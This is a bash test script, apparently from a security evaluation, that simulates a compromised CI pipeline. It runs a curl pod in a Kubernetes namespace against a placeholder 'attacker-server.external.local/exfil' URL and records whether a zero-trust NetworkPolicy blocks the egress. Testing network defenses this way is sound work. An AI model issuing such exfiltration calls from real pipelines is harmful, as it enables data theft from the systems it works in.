#!/bin/bash
# =============================================================================
# ATK-01: Compromised CI Pipeline — Data exfiltration attempt
# =============================================================================
set -euo pipefail

CONFIG="ztea"
while [[ $# -gt 0 ]]; do
  case $1 in --config) CONFIG="$2"; shift 2 ;; *) shift ;; esac
done

echo "=== ATK-01: Compromised CI Pipeline (config=${CONFIG}) ==="
RESULT_FILE="/tmp/atk-01-${CONFIG}.json"
TIMESTAMP=$(date -u +%Y-%m-%dT%H:%M:%SZ)

# Simulate: malicious CI task attempts to exfiltrate data via curl
NS="cicd"
if [[ "$CONFIG" == "traditional" ]]; then NS="mlops-traditional"; fi

echo "Attempting data exfiltration from CI namespace..."
EXFIL_RESULT=$(kubectl run atk01-exfil --rm -i --restart=Never \
  -n "${NS}" \
  --image=curlimages/curl:latest \
  --timeout=30s \
  -- curl -s -o /dev/null -w "%{http_code}" --connect-timeout 5 \
  "http://attacker-server.external.local/exfil" 2>&1 || echo "BLOCKED")

# Record result
cat > "${RESULT_FILE}" <<EOF
{
  "attack_id": "ATK-01",
  "attack_name": "Compromised CI Pipeline",
  "config": "${CONFIG}",
  "timestamp": "${TIMESTAMP}",
  "action": "curl to external attacker server from CI namespace",
  "expected_ztea": "BLOCKED by NetworkPolicy",
  "expected_traditional": "SUCCESS (no egress restriction)",
  "actual_result": "${EXFIL_RESULT}",
  "blocked": $([ "$EXFIL_RESULT" = "BLOCKED" ] && echo "true" || echo "false")
}
EOF

echo "Result: ${EXFIL_RESULT}"
cat "${RESULT_FILE}"
echo "=== ATK-01 complete ==="
